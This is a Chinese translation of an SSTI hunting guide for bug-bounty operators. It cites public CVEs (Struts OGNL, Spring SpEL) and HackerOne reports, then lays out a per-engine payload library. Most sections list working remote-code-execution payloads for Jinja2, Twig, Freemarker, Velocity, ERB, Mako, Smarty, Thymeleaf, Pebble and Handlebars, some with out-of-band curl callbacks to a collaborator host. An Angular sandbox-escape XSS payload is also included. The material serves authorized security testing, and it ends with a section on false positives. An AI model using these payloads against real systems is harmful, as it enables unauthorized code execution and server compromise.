> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-ssti.md](../../disclosed-reports/hunt-ssti.md)

# hunt-ssti — 模式库

> `hunt-ssti` 背后的模式与可验证公开示例。操作者级参考，并非完整枚举。引用的示例是广泛讨论的公开案例，任何读者都能搜索并验证；未引用的模式是来自公开赏金披露、CVE 公告和模板引擎文档的一般操作者知识积累。

服务端模板注入是现代 Web 栈中从"反射输入"到"远程代码执行"的最简单路径，因为模板引擎被设计来求值表达式，且大多数引擎随附可被攻击者改造成 shell 调用的内省原语（类遍历器、回调注册器、过滤器管道）。下面的模式按*每个引擎*组织，因为越过检测探针（`{{7*7}}`）的升级是引擎特定的——Jinja2 的类遍历器与 Twig 的过滤器回调技巧或 Freemarker 的 `?new()` 构造器毫无共同之处。检测需要三十秒；升级需要 payload 库，这正是本文档所提供的内容。

## 引用的公开示例

### PortSwigger Research — James Kettle，"服务端模板注入：面向现代 Web 应用的 RCE"（Server-Side Template Injection: RCE for the Modern Web App，2015）

- **来源：** Black Hat USA 2015 演讲及 James Kettle 的配套 PortSwigger Research 论文。发布于 portswigger.net/research；该演讲在随后的 SSTI 文献中被广泛引用，并构成每个现代模板注入速查表的基础。
- **模式形态：** Kettle 形式化了 SSTI 方法论——_检测、识别、利用_——并演示了操作者从"数学表达式被求值"到"引擎被指纹识别"再到"目标语言中的 RCE"的发现过程。论文引入了检测网格（`{{7*7}}`、`${7*7}`、`<%= 7*7 %>`、`#{7*7}`、`*{7*7}`）以及通过比较响应进行引擎指纹识别（`{{7*'7'}}` → `7777777` 是 Jinja2，`49` 是 Twig，错误则是其他东西）。
- **关键技巧：** 相同输入语法（`{{ ... }}`）由*服务端*模板引擎（Jinja2、Twig、Pebble、Liquid）和*客户端*框架（Angular、Vue、Mustache、浏览器中的 Handlebars）共享。操作者必须通过渲染发生的位置区分两者——服务端 SSTI 是 RCE 级别；客户端充其量是 XSS 级别。数学探针可区分——服务端返回 `49`，客户端将字面 `{{7*7}}` 渲染到页面（随后有时在沙箱中于客户端求值）。
- **重要性：** 十年后该论文仍是经典参考。每个已披露的 SSTI 报告都引用相同方法论。如果你对该类别不熟，先读论文，并将本文档用作 payload 库。

### Apache Struts OGNL 注入（CVE-2017-5638）——表达式语言 SSTI 变体

- **来源：** Apache Software Foundation 安全公告 S2-045 / S2-046。CVE-2017-5638。CISA 已知被利用漏洞目录。被用作 2017 年 Equifax 泄露的入口点（约 147 million 条记录，GAO-18-559 报告）。
- **模式形态：** Struts 2.3.5–2.3.31 和 2.5.x ≤ 2.5.10 中的 Jakarta Multipart 解析器在解析失败时，会将 `Content-Type` HTTP 头作为 OGNL 表达式求值。攻击者发送精心构造的 `Content-Type`，内含 OGNL payload（`%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...}` 调用 `Runtime.exec`）。
- **关键技巧：** "模板"不是 Jinja2/Twig 风格 HTML 模板——而是通过 OGNL 求值的*错误消息字符串*。同类漏洞，不同汇聚点。操作者经验：任何到达表达式语言求值器的字符串都是 SSTI 候选，包括头、错误模板、日志行和验证消息。
- **重要性：** SSTI 不总是在 `/render`、`/preview` 或 `/email-template` 中。它可以在对攻击者控制的字符串调用 EL 求值器的*任何*代码路径中。这也是 `hunt-rce` 的交叉引用（通过表达式语言的 RCE）。

### Spring Cloud Function SpEL 注入（CVE-2022-22963）

- **来源：** VMware Tanzu 安全公告 `cve-2022-22963`，2022 年三月。Spring Cloud Function ≤ 3.2.2（以及 ≤ 3.1.6）。在 `hunt-rce.md` 中交叉引用。
- **模式形态：** `spring.cloud.function.routing-expression` HTTP 头在任何路由逻辑之前被作为 Spring Expression Language (SpEL) 表达式求值。攻击者将头设为 `T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})`，JVM 便运行任意命令。
- **关键技巧：** SpEL 是 Spring 的模板/表达式语言，任何调用 `SpelExpressionParser.parseExpression(userInput).getValue(...)` 的代码路径都易受利用。CVE-2022-22963 中的基于头变体是一个实例——更常见的变体是错误消息中的 SpEL 求值、验证注解（`@Value("#{...}")`），以及使用 `*{...}` 语法的 Thymeleaf 模板。
- **重要性：** Spring SpEL 注入桥接 SSTI 和 RCE；边界大多是名义上的。始终用两者探测 Spring 应用：`${T(java.lang.Runtime)...}`（模板上下文）以及 `hunt-rce` 中记录的头。

### 已披露赏金项目中的 Velocity / Twig / Freemarker SSTI

- **来源：** HackerOne 和 Bugcrowd hacktivity feed，多年来跨 Uber、Shopify、Atlassian、GitLab 等机构的大量已披露 SSTI 报告。将此类别引用为广泛文档化，而非个别报告 ID。
- **模式形态：** 用户提供的模板字段（电子邮件主题、发票行项目、仪表板标题、"预览你的消息"功能、CMS WYSIWYG）通过 Velocity / Twig / Freemarker 在服务端渲染。渲染器与应用用于*合法*模板的是同一个，因此操作者可以访问模板语言允许的一切。在大多数披露案例中，由于未对用户提供的模板应用沙箱，引擎的 RCE 原语可直接到达。
- **关键技巧：** SSTI 几乎总是存在于开发者*有意*让用户编写模板语法的功能中（嵌入 `{{ first_name }}` 的邮件主题、CMS 预览、营销自动化）。漏洞是"我们让用户编写模板而未加沙箱"——而非"我们意外渲染了用户输入"。
- **重要性：** 挖掘方向是"找到声称用户可以使用占位符的功能"。该功能就是 SSTI 候选。营销自动化、交易型邮件设计器和 PDF 发票生成器是常年的收获。

## 已披露的 HackerOne 报告（已获赏金示例）

此类赏金已支付的公开披露，在以上研究/CVE 依据之上。目标已泛化；每个都链接其来源。

### 服务端模板注入 → RCE（已披露赏金示例）

- **来源：** 跨多个项目披露（<https://hackerone.com/reports/125980>, <https://hackerone.com/reports/164224>, <https://hackerone.com/reports/217790>）。
- **模式形态：** 用户输入被拼接到服务端模板（邮件模板、PDF 生成器、名称/标签字段）并求值。`{{7*7}}`/`${7*7}`/`#{7*7}` 返回 49 → 引擎执行攻击者表达式 → RCE。
- **关键技巧：** 在每个反射字段中发送引擎特定的算术探针，尤其是邮件/PDF/报告模板和 CMS 标签编辑器。命中后，按引擎升级到 `config`/`os`/`Runtime`。
- **重要性：** 可靠的 RCE 路径；Jinja2/Smarty/Freemarker SSTI 在已披露项目中通常支付五位数。

### 客户端模板注入（Angular/Vue）→ XSS/沙箱逃逸

- **来源：** 跨多个项目披露（<https://hackerone.com/reports/125027>）。
- **模式形态：** 框架模板表达式在客户端注入；沙箱逃逸把 `{{ }}` 求值变成脚本执行，即使在 CSP 下也是如此。
- **关键技巧：** 在 SPA 将用户输入作为模板渲染的地方探测 `{{constructor.constructor('alert(1)')()}}` 风格 payload。确认执行；记录框架版本。
- **重要性：** 绕过朴素 HTML 编码过滤器的 XSS，因为它乘坐的是模板引擎，而非原始 HTML。

### 更多已披露报告（此类）

- <https://hackerone.com/reports/423541>
- <https://hackerone.com/reports/2332623>

---

## 模式库

### 检测网格 — 用三个探针指纹识别引擎

- **怀疑情形：** 任何反射参数，特别是在名称/标题/主题/预览/模板字段中。邮件模板编辑器、PDF 发票生成器、仪表板标题、CMS 渲染字段。
- **测试：** 发送每个检测探针并观察响应：
  - `{{7*7}}` → `49` ⇒ Jinja2、Twig、Liquid、Pebble（用 `{{7*'7'}}` 进一步区分）。
  - `${7*7}` → `49` ⇒ Freemarker、Velocity、Spring SpEL（某些上下文中）、JSP EL。
  - `<%= 7*7 %>` → `49` ⇒ ERB（Ruby）。
  - `#{7*7}` → `49` ⇒ Mako（Python）、某些上下文中的 Ruby 字符串插值。
  - `*{7*7}` → `49` ⇒ Thymeleaf（`*{...}` 是 Thymeleaf 选择表达式）。
  - `{{7*'7'}}` → `7777777` ⇒ 确认 Jinja2（Twig 返回 `49`，因为 Twig 将字符串强制转为数字）。
- **验证：** 数字结果 `49`（或 `7777777`）出现在响应*主体*中，且正好在探针被反射的位置。返回字面 `{{7*7}}` 意味着*没有*发生服务端渲染——输入要么被当作纯文本，要么在客户端渲染。
- **赏金级别依据：** 仅检测为信息性；升级到 RCE 为 Critical。不要停在数学探针。

### Jinja2（Python — Flask、经 Jinja2 后端的 Django、Ansible）

- **怀疑情形：** `{{7*7}}` 返回 `49`。服务器是 Python（响应头、框架签名、Werkzeug 调试器、堆栈跟踪中的 `python`）。
- **测试：** 首先转储配置（证明引擎而不发射破坏性 payload）：
  ```
  {{ config }}
  {{ config.items() }}
  ```
  类遍历器到 `os.popen`：
  ```
  {{ ''.__class__.__mro__[1].__subclasses__() }}
  ```
  这会返回子类列表——找到 `<class 'subprocess.Popen'>` 或 `<class 'os._wrap_close'>` 的索引。然后：
  ```
  {{ ''.__class__.__mro__[1].__subclasses__()[<N>]('id', shell=True, stdout=-1).communicate() }}
  ```
  通过全局变量更短的现代路径：
  ```
  {{ cycler.__init__.__globals__.os.popen('id').read() }}
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
  {{ lipsum.__globals__['os'].popen('id').read() }}
  {{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
  ```
- **验证：** 命令输出（例如 `uid=0(root)...`）反射到响应中，或来自 `{{ ... popen('curl http://<collab>/') ... }}` 的 OOB 回调。
- **赏金级别依据：** Critical。Python Web 应用上的 Jinja2 SSTI 在几乎所有可达配置中都是直接 RCE。

### Twig（PHP — Symfony、Drupal 8+、Craft CMS）

- **怀疑情形：** `{{7*7}}` 返回 `49`，`{{7*'7'}}` 返回 `49`（而非 `7777777`）。PHP 后端（响应 `X-Powered-By: PHP`、`.php` 路径、Symfony Profiler）。
- **测试：** 自身环境注册技巧（在 Twig ≤ 2.x 和许多 3.x 配置上有效）：
  ```
  {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
  {{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
  ```
  带沙箱的 Twig 3.x 有时阻止 `_self`；尝试 `{{['id']|filter('system')}}` 或 `{{['id',1]|sort('system')}}`。
- **验证：** `id`（或任何 shell 命令）的输出出现在响应体中，或来自 `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("curl http://<collab>/")}}` 的 OOB 回调。
- **赏金级别依据：** Critical。Twig 逃逸存在，但多年来 `_self.env` 是经典绕过。

### Freemarker（Java — Apache OFBiz、Liferay、Atlassian Confluence）

- **怀疑情形：** `${7*7}` 返回 `49`。Java 后端（Java 异常、`X-Powered-By: Servlet`、Tomcat/Jetty 签名）。
- **测试：** 对 `Execute` 工具使用 `?new()` 构造器：
  ```
  <#assign x="freemarker.template.utility.Execute"?new()>${x("id")}
  ```
  较新 Freemarker 阻止 `ObjectConstructor`——尝试 `JythonRuntime`：
  ```
  <#assign x="freemarker.template.utility.JythonRuntime"?new()><@x>import os; os.popen('id').read()</@x>
  ```
- **验证：** 反射命令输出或 OOB 回调。
- **赏金级别依据：** Critical。

### Velocity（Java — 较旧 Confluence、Apache Roller、遗留 CMS）

- **怀疑情形：** `${7*7}` 返回 `49`，Freemarker 探针报错但 Velocity 未报错。
- **测试：**
  ```
  #set($e="exp")
  #set($a=$e.getClass().forName("java.lang.Runtime"))
  #set($b=$a.getMethod("getRuntime"))
  #set($c=$b.invoke(null,null))
  #set($d=$c.getClass().getMethod("exec",$e.getClass()))
  $d.invoke($c,"id")
  ```
  紧凑形式：
  ```
  #set($x="")##
  #set($rt=$x.class.forName("java.lang.Runtime").getRuntime())##
  $rt.exec("id")
  ```
- **验证：** 进程被派生；通过 OOB 确认（`$rt.exec("curl http://<collab>/")`）。
- **赏金级别依据：** Critical。

### ERB（Ruby — Rails、Sinatra）

- **怀疑情形：** `<%= 7*7 %>` 返回 `49`。Ruby 后端（`X-Powered-By: Phusion Passenger`、Rails 堆栈跟踪、错误中的 `.rb` 路径）。
- **测试：**
  ```
  <%= `id` %>
  <%= IO.popen('id').read %>
  <%= system('id') %>
  <%= Kernel.system('curl http://<collab>/') %>
  ```
- **验证：** 反射 `id` 输出或 OOB 回调。
- **赏金级别依据：** Critical。ERB 没有原生沙箱；如果用户输入到达 ERB.new，几乎必然 RCE。

### Mako（Python — Pyramid、较旧 Pylons）

- **怀疑情形：** `#{7*7}` 或 `${7*7}` 返回 `49` 且引擎签名为 Python。
- **测试：**
  ```
  <%import os; x=os.popen('id').read()%>${x}
  <%
  import os
  os.popen('id').read()
  %>
  ```
- **验证：** 反射输出或 OOB。
- **赏金级别依据：** Critical。

### Smarty（PHP — 较旧电子商务 / 论坛软件）

- **怀疑情形：** PHP 后端，模板中有 `{ ... }` 语法（不是 `{{ }}`）。较旧 Smarty（≤ 3.1.30）默认允许模板中的 PHP 执行。
- **测试：**
  ```
  {system('id')}
  {php}echo `id`;{/php}
  {if system('id')}{/if}
  ```
- **验证：** 反射输出或 OOB。
- **赏金级别依据：** Critical。

### Thymeleaf（Java — Spring Boot 默认模板引擎）

- **怀疑情形：** Spring 应用，模板使用 `*{...}` 或 `${...}` 语法。特别是*表达式预处理* `__${...}__` 和片段渲染功能。
- **测试：**
  ```
  *{T(java.lang.Runtime).getRuntime().exec('id')}
  ${T(java.lang.Runtime).getRuntime().exec('id')}
  ```
  片段渲染表达式预处理（CVE-2017-1320x 家族）：
  ```
  __${T(java.lang.Runtime).getRuntime().exec('id')}__
  ```
- **验证：** 进程被派生（默认在模板中无可见返回值——使用 OOB）。
- **赏金级别依据：** Critical。

### 自定义求值器中的 Spring SpEL 注入

- **怀疑情形：** Spring 应用，源码 grep 命中 `SpelExpressionParser`、`parseExpression`、`@Value("#{...}")` 且带用户输入。
- **测试：**
  ```
  T(java.lang.Runtime).getRuntime().exec('id')
  new java.lang.ProcessBuilder('id').start()
  T(org.springframework.cglib.core.ReflectUtils).defineClass(...)
  ```
- **验证：** 进程派生、OOB 回调。
- **赏金级别依据：** Critical。

### Pebble（Java — 替代 Spring Boot 模板引擎）

- **怀疑情形：** Java 应用使用 `.pebble` 模板或 `pom.xml` 中显式 Pebble。`{{7*7}}` 返回 `49`。
- **测试：**
  ```
  {{ "".getClass().forName("java.lang.Runtime").getRuntime().exec("id") }}
  {{ variable.getClass().forName("javax.script.ScriptEngineManager").newInstance().getEngineByName("js").eval("...") }}
  ```
- **验证：** OOB 或输出反射。
- **赏金级别依据：** Critical。

### Handlebars / Mustache 服务端渲染（Node.js）

- **怀疑情形：** Node.js 后端在服务端渲染 Handlebars（通常在 `express-handlebars` 配置或静态站点生成器中）。辅助函数可用用户输入注册。
- **测试：** 引擎没有原生 RCE 原语——必须滥用辅助函数注册：
  ```
  {{#with "constructor"}}{{#with split as |a|}}{{pop (push "alert(1)")}}{{/with}}{{/with}}
  ```
  更常见的是：原型污染链（`__proto__` 注入）到达 Handlebars 辅助函数，随后将污染属性作为代码求值。
- **验证：** OOB 回调或 `Function` 构造的代码触发。
- **赏金级别依据：** 串联时为 High 至 Critical。

### 服务端 Liquid（Shopify / Jekyll）

- **怀疑情形：** Shopify 店面预览、Jekyll 渲染的客户页面。`{{ 7 | times: 7 }}` 返回 `49`。
- **测试：** Liquid 被大量沙箱化且没有原生 RCE。寻找针对特定 Liquid 版本作为 CVE 发布的沙箱逃逸，或转向通过 `{{ settings }}`、`{{ shop }}`、`{{ customer }}` 字段转储的信息泄露。
- **验证：** 披露当前会话不应看到的字段信息。
- **赏金级别依据：** 单独为 Medium（信息泄露）；链接到 ATO 时为 High。

---

## 反模式（误报陷阱）

### `{{ }}` 在客户端渲染（Angular / Vue）被错误归类为 SSTI

- **表象：** 你将 `{{7*7}}` 粘贴进表单，查看渲染后的页面，看到 `49`。看起来像服务端模板注入。
- **实际情况：** `49` 是由 Angular、Vue、React 配合 mustache 插件或类似客户端框架在*浏览器*中渲染的。服务器返回字面 `{{7*7}}` 字符串；浏览器随后求值它。这是客户端模板注入（CSTI）——充其量是沙箱逃逸 XSS，绝不是服务器上的 RCE。
- **如何证伪：** 查看*原始* HTTP 响应（Burp、`curl --raw`）并 grep `{{7*7}}`。如果响应字节中存在字面字符串且 `49` 仅出现在渲染后的 DOM 中，则渲染是客户端的。服务端 SSTI 在原始响应字节中显示 `49`。标记纪律：将 `{{7*7}}` 与唯一标记字符串配对（例如 `SSTIPROBE-{random}`），并确认数学结果与正确渲染的标记在原始响应中共存。

### 探测 `{{7*7}}` 返回字面 `{{7*7}}` 被声称为"引擎指纹"

- **表象：** 响应包含未修改的 `{{7*7}}` 字面量——操作者想"好吧，不是 Jinja2/Twig，必然是某种其他引擎。"
- **实际情况：** *根本没有*发生模板渲染。字符串作为纯文本穿过。无论操作者对 payload 变体多有创意，这里都没有 SSTI 原语。
- **如何证伪：** **主体差异规则（Body-Diff Rule）。** 比较 `{{7*7}}` 的响应与 `{{NotARealVariable}}` 的响应。如果两者都原样返回字面字符串且无错误，则输入被当作惰性文本。SSTI 需要*某种*求值通道；如果检测网格探针（`{{}}`、`${}`、`<%=%>`、`#{}`、`*{}`）没有一个使主体、错误或状态发生任何变化，则这里没有模板注入原语。

### 剥离 `{{}}` 的 Markdown / HTML 清理器被声称为绕过

- **表象：** 应用使用剥离 `{{7*7}}` 的 Markdown 渲染器。你发现 `{{7&#42;7}}`（HTML 编码的星号）未被剥离，并在渲染输出中显示 `49`。
- **实际情况：** Markdown 渲染器在模板处理*之后*才解码实体，因此到达模板的是 `{{7&#42;7}}`（不是有效表达式），而渲染的是实体解码后的字面量——如果渲染器也在某处将 `7*7` 作为数学求值，它仍会显示 `49`，但更可能只是由于星号解码而显示字面 `7*7`。
- **如何证伪：** 计算响应中表达式的结果。如果响应显示字面 `7*7`（而非 `49`），则未发生求值。如果显示 `49`，通过更改操作数确认——`{{8&#42;9}}` 应显示 `72`。如果不是，则 `49` 是字面巧合，而非求值。

### 来自错误堆栈跟踪的"引擎指纹"在无 RCE 证明时被声称

- **表象：** 你发送 `{{7*7}}`，响应包含提及 `jinja2.exceptions.TemplateSyntaxError` 的堆栈跟踪。你报告"Jinja2 中的 SSTI"。
- **实际情况：** 堆栈跟踪证明到达了*某些* Jinja2 代码——但可达的 Jinja2 上下文可能是使用 `render_template()`（从磁盘加载文件，而非用户输入）的*可信*模板，而非 `render_template_string()`（渲染字符串，即 SSTI 汇聚点）。用户输入可能到达 `TemplateSyntaxError` 是因为它被传给现有模板*内部*的变量，模板渲染器正确转义了它——但解析器仍抱怨语法。
- **如何证伪：** **OOB 闸门。** 真正的 SSTI 必须产生副作用——Collaborator 回调、文件写入、命令输出。发射 `{{ ''.__class__.__mro__[1].__subclasses__()[<N>]('curl http://<collab>/', shell=True, stdout=-1).communicate() }}` 并等待。无回调 → 无 RCE → 不可报告为 RCE。将信息泄露（堆栈跟踪）以低严重性单独报告。

### 客户端 WYSIWYG 的预览"在服务端执行"

- **表象：** 邮件模板构建器显示 `{{ user.first_name }}` 的"预览"并正确替换用户名。你假定预览是服务端渲染，注入 `{{7*7}}` → 响应显示 `49`。报告为 SSTI。
- **实际情况：** 许多邮件模板构建器仅在用户点击 Send 时才在服务端渲染预览（此时实际 SMTP 路径运行真实模板引擎），但 UI 中的实时预览由 JS 模板库（Mustache.js、Handlebars.js、自定义）在客户端渲染。预览中的 `49` 是浏览器渲染的。
- **如何证伪：** **发送真实测试邮件**（或触发实际投递路径）并观察收件端数学是否执行。如果预览显示 `49` 但投递的邮件显示字面 `{{7*7}}`，则预览是客户端的。如果邮件也显示 `49`，且你能串联到从*邮件投递服务器 IP*触发 OOB 的类遍历器 payload，则你有真正的 SSTI。标记纪律：每个探针使用唯一 Collaborator 子域，以便通过源 IP 识别投递服务器。
